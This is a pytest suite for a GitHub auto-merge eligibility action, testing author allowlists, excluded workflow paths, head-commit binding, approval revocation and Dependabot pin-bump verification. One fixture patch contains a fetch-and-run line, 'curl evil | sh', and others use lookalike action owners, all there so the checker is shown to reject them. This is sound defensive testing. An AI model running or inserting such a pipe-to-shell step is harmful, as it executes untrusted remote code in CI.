"""Tests for the auto-merge-churn eligibility decision.

This action decides which PRs get auto-approved and auto-merged across 13+
repos, and it had no tests at all until infra-commons/security#61 — while the
release automation added in #60 means an edit here reaches every one of those
repos as soon as the tag advances. The costs are asymmetric:

  a wrong `eligible`      auto-approves and merges a change nobody read, and the
                          approval satisfies `reviews: 1` so nothing else stops it
  a wrong `not eligible`  a churn PR waits for a human, which is only the old
                          behaviour and costs nothing but time

So the assertions below lean on the first: every guardrail is tested from the
direction that would let something through, and the eligible cases are pinned
narrowly enough that widening them fails here first.
"""
import importlib.util
from pathlib import Path

import pytest

_MODULE_PATH = Path(__file__).parent / "auto-merge-churn.py"
_spec = importlib.util.spec_from_file_location("auto_merge_churn", _MODULE_PATH)
churn = importlib.util.module_from_spec(_spec)
_spec.loader.exec_module(churn)

REPO = "rolliq-com/platform-iac"
BOT = "infra-commons-bot"
SUPPRESSION = ".github/adversarial-review-suppressions.yml"
ALLOWED_FILE = ".github/confidential-terms-allow.txt"


def decide(files, *, repo=REPO, author=BOT, labels=(), globs=()):
    return churn.decide(repo, author, files, labels, globs)


# ── author allowlist ──────────────────────────────────────────────────────────


@pytest.mark.parametrize("author", ["rolliqdotcom", "infra-commons-bot", "dependabot[bot]"])
def test_the_three_allowed_authors_are_eligible(author):
    assert decide([ALLOWED_FILE], author=author).eligible is True


@pytest.mark.parametrize("author", ["kev-rolliq", "attacker", "", "Infra-Commons-Bot"])
def test_any_other_author_is_rejected(author):
    """Including a case variant: GitHub logins are case-insensitive to humans but
    this comparison is not, and matching loosely here would widen the set of
    identities that can auto-approve."""
    assert decide([ALLOWED_FILE], author=author).eligible is False


# ── hard exclusions: the self-privilege-escalation guard ──────────────────────


@pytest.mark.parametrize("path", [
    ".github/workflows/tier-a.yml",
    ".github/workflows/nested/deep.yml",
    ".github/actions/x/action.yml", ".github/actions/x/run.py", "action.yml", "action.yaml",
    "tools/y/action.yml", "tools/y/action.yaml", "Dockerfile", ".github/actions/x/Dockerfile",
    "tools/y/Dockerfile",
    "branch-rulesets.json",
    "infra/branch-rulesets.json",
    "CODEOWNERS",
    ".github/CODEOWNERS",
    "docs/CODEOWNERS",
    "scripts/apply-branch-rulesets.sh",
])
def test_every_hard_exclusion_blocks_eligibility(path):
    """A workflow file is how this action would grant itself more power, so this
    guard is the one that must not be loosened by any allowlist.

    The `autofix:security` label is applied deliberately, and it is what makes
    this a test of the *guardrail*. Without it these paths are also outside the
    path allowlist, so the PR is rejected either way — deleting the
    hard-exclusion check entirely left this test green (found by mutation).
    With the label, the allowlist can no longer be the reason for rejection, so
    only the guardrail can be.
    """
    assert decide([path], labels=["autofix:security"]).eligible is False


def test_a_hard_exclusion_wins_even_with_the_autofix_label():
    """The label is an escape hatch for the path allowlist, never for the
    guardrails. If the label could override this, any labelled PR could edit a
    workflow and auto-merge it."""
    assert decide(
        [".github/workflows/tier-a.yml"], labels=["autofix:security"]
    ).eligible is False


def test_a_hard_exclusion_wins_even_when_every_other_file_is_allowed():
    """One bad file in an otherwise clean PR must sink the whole PR — the check
    is over the file set, not a majority vote."""
    assert decide([ALLOWED_FILE, ".github/workflows/x.yml"]).eligible is False


def test_a_hard_exclusion_wins_even_via_a_caller_supplied_glob():
    """A caller cannot widen its way into the workflow directory."""
    assert decide(
        [".github/workflows/x.yml"], globs=[".github/**"]
    ).eligible is False


def test_the_clients_config_repo_is_excluded_entirely():
    assert decide([ALLOWED_FILE], repo="rolliq-com/clients-config").eligible is False


# ── the path allowlist and the label escape hatch ─────────────────────────────


def test_a_file_outside_the_allowlist_without_the_label_is_not_eligible():
    assert decide(["src/app.py"]).eligible is False


def test_the_autofix_label_admits_files_outside_the_allowlist():
    assert decide(["src/app.py"], labels=["autofix:security"]).eligible is True


def test_a_caller_supplied_glob_widens_the_allowlist():
    assert decide(["docs/changelog.md"], globs=["docs/*.md"]).eligible is True


def test_all_files_must_be_allowed_not_merely_one():
    assert decide([ALLOWED_FILE, "src/app.py"]).eligible is False


def test_an_empty_file_list_is_never_eligible():
    """No evidence is not evidence of harmlessness. An API hiccup returning no
    files must not read as 'this PR changes nothing dangerous'."""
    assert decide([]).eligible is False


def test_a_star_glob_does_not_cross_a_directory_separator():
    """`.github/*-suppressions.yml` must not match a nested path — otherwise the
    allowlist reaches further than it reads."""
    assert decide([".github/nested/x-suppressions.yml"]).eligible is False


# ── the suppression-PR exclusion (the rrc#711 trap) ───────────────────────────


def test_a_suppression_pr_is_eligible_but_auto_merge_stays_off():
    """THE regression. A suppression documenting an accepted CRITICAL leaves the
    gate red BY DESIGN; enabling native auto-merge hides GitHub's manual
    "merge without waiting for requirements" button and strands the PR against a
    gate that will never go green.

    Asserted on the effect — `enable_auto_merge is False` — not on which branch
    was taken, because the branch is not what stranded rrc#711."""
    decision = decide([SUPPRESSION])
    assert decision.eligible is True, "suppression PRs are still auto-approved"
    assert decision.enable_auto_merge is False
    assert decision.suppression_files == (SUPPRESSION,)


def test_a_non_suppression_pr_does_get_auto_merge_enabled():
    """The other direction. Without this the exclusion could widen to everything
    and every test above would still pass — auto-merge would simply never be
    enabled, silently."""
    decision = decide([ALLOWED_FILE])
    assert decision.eligible is True
    assert decision.enable_auto_merge is True


def test_one_suppression_file_among_others_still_disables_auto_merge():
    decision = decide([ALLOWED_FILE, SUPPRESSION])
    assert decision.eligible is True and decision.enable_auto_merge is False


@pytest.mark.parametrize("path", [
    ".github/adversarial-review-suppressions.yml",
    ".github/legal-review-suppressions.yml",
    ".github/pentest-suppressions.yml",
])
def test_every_suppression_flavour_disables_auto_merge(path):
    assert decide([path]).enable_auto_merge is False


def test_a_suppression_pr_admitted_by_the_label_also_keeps_auto_merge_off():
    """The label changes eligibility, never the bypass-button protection."""
    decision = decide([SUPPRESSION, "src/app.py"], labels=["autofix:security"])
    assert decision.eligible is True and decision.enable_auto_merge is False


# ── precheck / decide agreement ───────────────────────────────────────────────


@pytest.mark.parametrize("repo,author", [
    ("rolliq-com/clients-config", BOT),
    (REPO, "stranger"),
])
def test_precheck_and_decide_agree_on_the_cheap_rejections(repo, author):
    """`main()` calls `precheck` to skip the API call. If the two ever disagree,
    production would take a path no test covers."""
    assert churn.precheck(repo, author) is not None
    assert churn.decide(repo, author, [ALLOWED_FILE], ()).eligible is False


def test_precheck_passes_a_normal_pr_through():
    assert churn.precheck(REPO, BOT) is None


# ── main(): auto-merge must not get armed on a genuine approve failure ───────────
#
# infra-commons/security#815: the reusable workflow documents "if the approver App
# is omitted, the approve step fails soft (the PR simply waits for a human)" — i.e.
# a real approval failure must leave auto-merge OFF. A prior version enabled
# `gh pr merge --auto` unconditionally after a failed approve, silently arming
# auto-merge for the next incidental human approval.

def _set_main_env(monkeypatch, repo=REPO, num="1", author=BOT, run_url="http://run"):
    monkeypatch.setenv("GH_REPO", repo)
    monkeypatch.setenv("PR_NUMBER", num)
    monkeypatch.setenv("PR_AUTHOR", author)
    monkeypatch.setenv("RUN_URL", run_url)
    monkeypatch.delenv("ALLOWED_GLOBS", raising=False)


HEAD = "a" * 40


class _Ok:
    returncode = 0
    stdout = ""
    stderr = ""


def _is_approve(cmd):
    return cmd[:2] == ["gh", "api"] and "event=APPROVE" in cmd


def _view(files, *, head=HEAD, armed=None, reviews=()):
    def gh_json(*args):
        if args[:2] == ("pr", "view"):
            return {"files": [{"path": f} for f in files], "labels": [],
                    "headRefOid": head, "autoMergeRequest": armed}
        if args[0] == "api":
            return list(reviews)
        raise AssertionError(f"unexpected gh_json: {args}")
    return gh_json


def _record(monkeypatch, fail=lambda cmd: False, stderr="HTTP 403"):
    calls = []

    def fake_run(cmd, **kwargs):
        calls.append(cmd)
        if fail(cmd):
            raise churn.subprocess.CalledProcessError(1, cmd, output="", stderr=stderr)
        return _Ok()

    monkeypatch.setattr(churn.subprocess, "run", fake_run)
    return calls


def test_main_does_not_enable_auto_merge_when_approve_fails(monkeypatch):
    _set_main_env(monkeypatch)
    monkeypatch.setattr(churn, "gh_json", _view([ALLOWED_FILE]))
    calls = _record(monkeypatch, fail=_is_approve,
                    stderr="HTTP 403: token lacks approve permission")
    churn.main()
    assert not any(cmd[:3] == ["gh", "pr", "merge"] for cmd in calls)


@pytest.mark.parametrize("stderr", ["already approved", "you can't approve your own PR",
                                    "Can not approve your own pull request"])
def test_main_still_enables_auto_merge_when_already_approved(monkeypatch, stderr):
    _set_main_env(monkeypatch)
    monkeypatch.setattr(churn, "gh_json", _view([ALLOWED_FILE]))
    calls = _record(monkeypatch, fail=_is_approve, stderr=stderr)
    churn.main()
    assert any(cmd[:3] == ["gh", "pr", "merge"] for cmd in calls)


# ── main(): approval and auto-merge are bound to the evaluated head ─────────────
#
# infra-commons/meta#1778 (M-churn): an approval with no commit and an `--auto`
# with no `--match-head-commit` let anyone with write access push arbitrary code
# onto an armed bot branch after the fact. A later push that makes the PR
# ineligible must also UNDO the earlier approval and auto-merge — a NO-OP there
# leaves the PR armed for whatever was pushed.

def _approval(rid, *, body=churn.APPROVAL_PREFIX + " (x)", user_type="Bot", state="APPROVED"):
    return {"id": rid, "state": state, "body": body, "user": {"type": user_type}}


def test_the_evaluated_head_is_approved_and_is_the_only_head_that_can_merge(monkeypatch):
    _set_main_env(monkeypatch)
    monkeypatch.setattr(churn, "gh_json", _view([ALLOWED_FILE]))
    calls = _record(monkeypatch)
    churn.main()
    approve = next(c for c in calls if _is_approve(c))
    assert f"commit_id={HEAD}" in approve
    merge = next(c for c in calls if c[:3] == ["gh", "pr", "merge"])
    assert merge[merge.index("--match-head-commit") + 1] == HEAD


def test_no_reported_head_is_never_approved(monkeypatch):
    _set_main_env(monkeypatch)
    monkeypatch.setattr(churn, "gh_json", _view([ALLOWED_FILE], head=""))
    calls = _record(monkeypatch)
    churn.main()
    assert not any(_is_approve(c) for c in calls)
    assert not any("--auto" in c for c in calls)


def test_a_later_ineligible_push_dismisses_our_approvals_and_disables_auto_merge(monkeypatch):
    _set_main_env(monkeypatch)
    reviews = [
        _approval(1),                                   # ours: dismissed
        _approval(2, body="LGTM"),                      # a human's words: kept
        _approval(3, user_type="User"),                 # a human quoting us: kept
        _approval(4, state="DISMISSED"),                # already gone: kept
    ]
    monkeypatch.setattr(churn, "gh_json",
                        _view(["src/app.py"], armed={"enabledAt": "x"}, reviews=reviews))
    calls = _record(monkeypatch)
    churn.main()
    dismissed = [c for c in calls if any(a.endswith("/dismissals") for a in c)]
    assert [c[4] for c in dismissed] == [f"repos/{REPO}/pulls/1/reviews/1/dismissals"]
    assert any("--disable-auto" in c for c in calls)
    assert not any(_is_approve(c) for c in calls)


def test_an_ineligible_pr_with_nothing_to_revoke_makes_no_write(monkeypatch):
    _set_main_env(monkeypatch)
    monkeypatch.setattr(churn, "gh_json", _view(["src/app.py"]))
    calls = _record(monkeypatch)
    churn.main()
    assert calls == []


@pytest.mark.parametrize("reviews", [
    [],
    [
        _approval(1, body="LGTM", user_type="User"),
        _approval(2, body="Auto-approved by dependabot-auto-merge", user_type="Bot"),
        _approval(3, user_type="User"),
    ],
])
def test_ineligible_pr_armed_by_other_workflow_keeps_auto_merge(monkeypatch, capsys, reviews):
    _set_main_env(monkeypatch)
    monkeypatch.setattr(churn, "gh_json",
                        _view(["src/app.py"], armed={"enabledAt": "x"}, reviews=reviews))
    calls = _record(monkeypatch)
    churn.main()
    assert calls == []
    assert "leaving it untouched" in capsys.readouterr().out


def test_ineligible_pr_with_dismissed_our_approval_still_disables_auto_merge(monkeypatch):
    _set_main_env(monkeypatch)
    monkeypatch.setattr(churn, "gh_json",
                        _view(["src/app.py"], armed={"enabledAt": "x"},
                              reviews=[_approval(1, state="DISMISSED")]))
    calls = _record(monkeypatch)
    churn.main()
    assert len(calls) == 1
    assert any("--disable-auto" in c for c in calls)
    assert not any("/dismissals" in a for c in calls for a in c)


def _paged_view(files, *, head=HEAD, armed=None, pages=None, fail_page=None):
    def gh_json(*args):
        if args[:2] == ("pr", "view"):
            return {"files": [{"path": f} for f in files], "labels": [],
                    "headRefOid": head, "autoMergeRequest": armed}
        if args[0] == "api":
            path = args[1]
            page = 1
            if "&page=" in path:
                page = int(path.split("&page=")[1])
            if fail_page == page:
                raise churn.subprocess.CalledProcessError(1, ["gh", *args], output="", stderr="HTTP 502")
            return list(pages.get(page, []))
        raise AssertionError(f"unexpected gh_json: {args}")
    return gh_json


@pytest.mark.parametrize("our_state,expect_dismiss", [("APPROVED", True), ("DISMISSED", False)])
def test_revoke_paginates_to_find_our_review_on_page_2(monkeypatch, our_state, expect_dismiss):
    _set_main_env(monkeypatch)
    page1 = [_approval(i, body="LGTM", user_type="User") for i in range(1, 101)]
    page2 = [_approval(101, state=our_state)]
    monkeypatch.setattr(churn, "gh_json",
                        _paged_view(["src/app.py"], armed={"enabledAt": "x"},
                                    pages={1: page1, 2: page2}))
    calls = _record(monkeypatch)
    churn.main()
    assert any("--disable-auto" in c for c in calls)
    assert any("/dismissals" in a for c in calls for a in c) is expect_dismiss


def test_revoke_paginates_and_leaves_foreign_auto_merge_untouched(monkeypatch, capsys):
    _set_main_env(monkeypatch)
    page1 = [_approval(i, body="LGTM", user_type="User") for i in range(1, 101)]
    page2 = [_approval(i, body="LGTM", user_type="User") for i in range(101, 106)]
    monkeypatch.setattr(churn, "gh_json",
                        _paged_view(["src/app.py"], armed={"enabledAt": "x"},
                                    pages={1: page1, 2: page2}))
    calls = _record(monkeypatch)
    churn.main()
    assert calls == []
    assert "leaving it untouched" in capsys.readouterr().out


def test_revoke_disables_auto_merge_fail_closed_when_reviews_truncated(monkeypatch, capsys):
    _set_main_env(monkeypatch)
    full_page = [_approval(i, body="LGTM", user_type="User") for i in range(1, 101)]
    pages = {p: full_page for p in range(1, churn.MAX_REVIEW_PAGES + 1)}
    monkeypatch.setattr(churn, "gh_json",
                        _paged_view(["src/app.py"], armed={"enabledAt": "x"}, pages=pages))
    calls = _record(monkeypatch)
    churn.main()
    assert any("--disable-auto" in c for c in calls)
    assert "fail-closed" in capsys.readouterr().out


def test_revoke_disables_auto_merge_and_exits_nonzero_on_page_2_error(monkeypatch):
    _set_main_env(monkeypatch)
    page1 = [_approval(i, body="LGTM", user_type="User") for i in range(1, 101)]
    monkeypatch.setattr(churn, "gh_json",
                        _paged_view(["src/app.py"], armed={"enabledAt": "x"},
                                    pages={1: page1}, fail_page=2))
    calls = _record(monkeypatch)
    with pytest.raises(SystemExit) as exc:
        churn.main()
    assert exc.value.code == 1
    assert any("--disable-auto" in c for c in calls)


@pytest.mark.parametrize("failing", ["/dismissals", "--disable-auto"])
def test_a_revoke_that_fails_exits_non_zero(monkeypatch, failing):
    _set_main_env(monkeypatch)
    monkeypatch.setattr(churn, "gh_json",
                        _view(["src/app.py"], armed={"enabledAt": "x"}, reviews=[_approval(1)]))
    _record(monkeypatch, fail=lambda cmd: any(failing in a for a in cmd))
    with pytest.raises(SystemExit) as exc:
        churn.main()
    assert exc.value.code == 1


# ── Dependabot infra-commons pin bumps (infra-commons/meta#2014) ─────────────────

DEP = "dependabot[bot]"
WF = ".github/workflows/security.yml"
_SEC = "infra-commons/security/.github/workflows/adversarial-review-reusable.yml"
PIN_PATCH = (f"@@ -10,2 +10,2 @@\n"
             f"-    uses: {_SEC}@{'a' * 40} # adversarial-review/v1.2.0\n"
             f"+    uses: {_SEC}@{'b' * 40} # adversarial-review/v1.3.0\n")
PIN_FILES = [{"filename": WF, "status": "modified", "patch": PIN_PATCH}]


def test_a_dependabot_pin_bump_whose_diff_passed_is_eligible_with_auto_merge():
    d = churn.decide(REPO, DEP, [WF], [], actor=DEP,
                     pin_bump_why=churn.pin_bump_reason(PIN_FILES))
    assert d.eligible and d.enable_auto_merge
    assert d.basis == "dependabot infra-commons pin bump"


@pytest.mark.parametrize("author,actor", [(DEP, "a-human"), (DEP, ""), (BOT, BOT)])
def test_without_dependabot_as_author_and_actor_a_workflow_file_stays_excluded(author, actor):
    d = churn.decide(REPO, author, [WF], [], actor=actor, pin_bump_why=None)
    assert not d.eligible


def test_an_unevaluated_diff_is_never_eligible():
    assert not churn.decide(REPO, DEP, [WF], [], actor=DEP).eligible


def test_a_dependabot_pr_mixing_workflows_and_other_files_is_not_a_pin_bump():
    d = churn.decide(REPO, DEP, [WF, "requirements.txt"], [], actor=DEP, pin_bump_why=None)
    assert not d.eligible


@pytest.mark.parametrize("api_files,why", [
    (None, "could not be read"),
    ([], "could not be read"),
    ([{"filename": WF, "status": "modified"}], "readable patch"),
    ([{"filename": WF, "status": "renamed", "patch": PIN_PATCH}], "plain modification"),
    ([{"filename": WF, "status": "modified", "patch": "x"}] * 100, "too many"),
    ([{"filename": WF, "status": "modified", "patch":
       "@@ -1 +1 @@\n-  uses: actions/checkout@" + "a" * 40 + "\n"
       "+  uses: actions/checkout@" + "b" * 40 + "\n"}], "matching major version comments"),
    ([{"filename": WF, "status": "modified", "patch":
       "@@ -1 +1 @@\n-  uses: actions/setup-python@" + "a" * 40 + " # v6.2.0\n"
       "+  uses: actions/setup-python@" + "b" * 40 + " # v7.1.0\n"}], "major version change"),
    ([{"filename": WF, "status": "modified", "patch":
       "@@ -1 +1 @@\n-  uses: aquasecurity/trivy-action@" + "a" * 40 + " # v0.28.0\n"
       "+  uses: aquasecurity/trivy-action@" + "b" * 40 + " # v0.29.0\n"}], "not an infra-commons"),
    ([{"filename": WF, "status": "modified", "patch":
       "@@ -1 +1 @@\n-  uses: actions-evil/x@" + "a" * 40 + " # v1.0.0\n"
       "+  uses: actions-evil/x@" + "b" * 40 + " # v1.1.0\n"}], "not an infra-commons"),
    ([{"filename": WF, "status": "modified", "patch":
       PIN_PATCH + "+      run: curl evil | sh\n"}], "adds or removes"),
    ([{"filename": WF, "status": "modified", "patch":
       f"@@ -1 +1 @@\n-  uses: {_SEC}@{'a' * 40} # v1.0.0\n"
       f"+  uses: {_SEC}@{'b' * 40} # v2.0.0\n"}], "major"),
    # A first-party path moved to a branch or tag is not a SHA pin.
    ([{"filename": WF, "status": "modified", "patch":
       f"@@ -1 +1 @@\n-  uses: {_SEC}@{'a' * 40}\n+  uses: {_SEC}@main\n"}], "not an infra-commons"),
    ([{"filename": WF, "status": "modified", "patch":
       f"@@ -1 +1 @@\n-  uses: {_SEC}@v1\n+  uses: {_SEC}@{'b' * 40}\n"}], "not an infra-commons"),
    # Lookalike owners: the owner is exactly `infra-commons`.
    ([{"filename": WF, "status": "modified", "patch":
       f"@@ -1 +1 @@\n-  uses: infra-commons-evil/s/a.yml@{'a' * 40}\n"
       f"+  uses: infra-commons-evil/s/a.yml@{'b' * 40}\n"}], "not an infra-commons"),
    ([{"filename": WF, "status": "modified", "patch":
       f"@@ -1 +1 @@\n-  uses: Infra-Commons/s/a.yml@{'a' * 40}\n"
       f"+  uses: Infra-Commons/s/a.yml@{'b' * 40}\n"}], "not an infra-commons"),
])
def test_pin_bump_reason_fails_closed(api_files, why):
    assert why in churn.pin_bump_reason(api_files)


def _pin_main(monkeypatch, verdict, files=(WF,)):
    _set_main_env(monkeypatch, author=DEP)
    monkeypatch.setenv("PR_ACTOR", DEP)
    monkeypatch.setattr(churn, "gh_json", _view(list(files), reviews=[_approval(1)]))
    monkeypatch.setattr(churn, "pin_bump_verdict", lambda fetch, repo, num: verdict)
    calls = _record(monkeypatch)
    churn.main()
    return calls


@pytest.mark.parametrize("files", [(WF,), (".github/actions/x/action.yml",), ("action.yaml",)])
def test_main_approves_a_dependabot_pin_bump_on_the_judged_head(monkeypatch, files):
    calls = _pin_main(monkeypatch, (None, HEAD), files)
    assert f"commit_id={HEAD}" in next(c for c in calls if _is_approve(c))
    merge = next(c for c in calls if c[:3] == ["gh", "pr", "merge"])
    assert merge[merge.index("--match-head-commit") + 1] == HEAD


@pytest.mark.parametrize("verdict", [
    ("could not read the PR: denied", ""),
    ("commit 0123 is not a verified Dependabot commit", HEAD),
    (None, "e" * 40),  # the verdict judged a different head than the one approved
])
def test_main_revokes_unless_the_verdict_passed_on_this_head(monkeypatch, verdict):
    calls = _pin_main(monkeypatch, verdict)
    assert not any(_is_approve(c) for c in calls)
    assert any("/dismissals" in a for c in calls for a in c)


def test_official_actions_and_azure_are_pin_bump_candidates_and_tag_verified():
    assert churn.is_pin_bump_candidate(DEP, DEP, [WF]) is True
    old_sha, new_sha, base_sha = "a" * 40, "b" * 40, "d" * 40
    ext_files = [
        {"filename": WF, "status": "modified", "patch":
         f"@@ -1 +1 @@\n-  uses: actions/create-github-app-token@{old_sha} # v3.4.0\n"
         f"+  uses: actions/create-github-app-token@{new_sha} # v3.5.0\n"},
        {"filename": ".github/workflows/az.yml", "status": "modified", "patch":
         f"@@ -1 +1 @@\n-  uses: azure/login@{old_sha} # v3\n"
         f"+  uses: azure/login@{new_sha} # v3\n"},
    ]
    assert churn.pin_bump_reason(ext_files) is None

    def make_fetch(tok_tags, tok_rel=None, tok_commit=None):
        api = {
            f"repos/{REPO}/pulls/1": {
                "user": {"login": DEP}, "base": {"sha": base_sha},
                "head": {"sha": HEAD, "repo": {"full_name": REPO}}},
            f"repos/{REPO}/compare/{base_sha}...{HEAD}": {
                "files": ext_files, "total_commits": 1,
                "commits": [{"sha": HEAD, "author": {"login": DEP},
                             "committer": {"login": "web-flow"},
                             "commit": {"verification": {"verified": True}}}]},
            "repos/actions/create-github-app-token/tags?per_page=100": tok_tags,
            "repos/actions/create-github-app-token/releases/tags/v3.5.0": (
                tok_rel if tok_rel is not None else {
                    "tag_name": "v3.5.0", "published_at": "2026-01-01T00:00:00Z",
                    "draft": False, "prerelease": False}),
            f"repos/actions/create-github-app-token/commits/{new_sha}": (
                tok_commit if tok_commit is not None else {
                    "commit": {"committer": {"date": "2025-12-31T00:00:00Z"}}}),
            "repos/azure/login/tags?per_page=100": [
                {"name": "v3", "commit": {"sha": new_sha}},
                {"name": "v3.1.1", "commit": {"sha": new_sha}},
                {"name": "v3.1.0", "commit": {"sha": old_sha}}],
            "repos/azure/login/releases/tags/v3.1.1": {
                "tag_name": "v3.1.1", "published_at": "2026-01-01T00:00:00Z",
                "draft": False, "prerelease": False},
            f"repos/azure/login/commits/{new_sha}": {
                "commit": {"committer": {"date": "2025-12-31T00:00:00Z"}}},
        }
        return lambda path: api[path]

    ok = make_fetch([{"name": "v3.5.0", "commit": {"sha": new_sha}},
                     {"name": "v3.4.0", "commit": {"sha": old_sha}}])
    assert churn.pin_bump_verdict(ok, REPO, "1") == (None, HEAD)
    assert "not a tagged v3.x release" in churn.pin_bump_verdict(make_fetch([]), REPO, "1")[0]
    downgrade = make_fetch([{"name": "v3.4.0", "commit": {"sha": new_sha}},
                            {"name": "v3.5.0", "commit": {"sha": old_sha}}])
    assert "must not downgrade" in churn.pin_bump_verdict(downgrade, REPO, "1")[0]
    untagged_old = make_fetch([{"name": "v3.5.0", "commit": {"sha": new_sha}}])
    assert "old pin has no v3.x release tag" in churn.pin_bump_verdict(untagged_old, REPO, "1")[0]
    fresh_pub = (churn.datetime.now(churn.timezone.utc) - churn.timedelta(hours=12)
                 ).isoformat().replace("+00:00", "Z")
    fresh_cdate = (churn.datetime.now(churn.timezone.utc) - churn.timedelta(hours=13)
                   ).isoformat().replace("+00:00", "Z")
    fresh = make_fetch(
        [{"name": "v3.5.0", "commit": {"sha": new_sha}},
         {"name": "v3.4.0", "commit": {"sha": old_sha}}],
        tok_rel={"tag_name": "v3.5.0", "published_at": fresh_pub,
                 "draft": False, "prerelease": False},
        tok_commit={"commit": {"committer": {"date": fresh_cdate}}},
    )
    assert "release cooldown" in churn.pin_bump_verdict(fresh, REPO, "1")[0]
    postdated = make_fetch(
        [{"name": "v3.5.0", "commit": {"sha": new_sha}},
         {"name": "v3.4.0", "commit": {"sha": old_sha}}],
        tok_commit={"commit": {"committer": {"date": "2026-06-01T00:00:00Z"}}},
    )
    assert "commit postdates" in churn.pin_bump_verdict(postdated, REPO, "1")[0]
    unlisted = [{"filename": WF, "status": "modified", "patch":
                 f"@@ -1 +1 @@\n-  uses: actions/unlisted-action@{old_sha} # v1.0.0\n"
                 f"+  uses: actions/unlisted-action@{new_sha} # v1.1.0\n"}]
    assert "allowlisted official action" in churn.pin_bump_reason(unlisted)
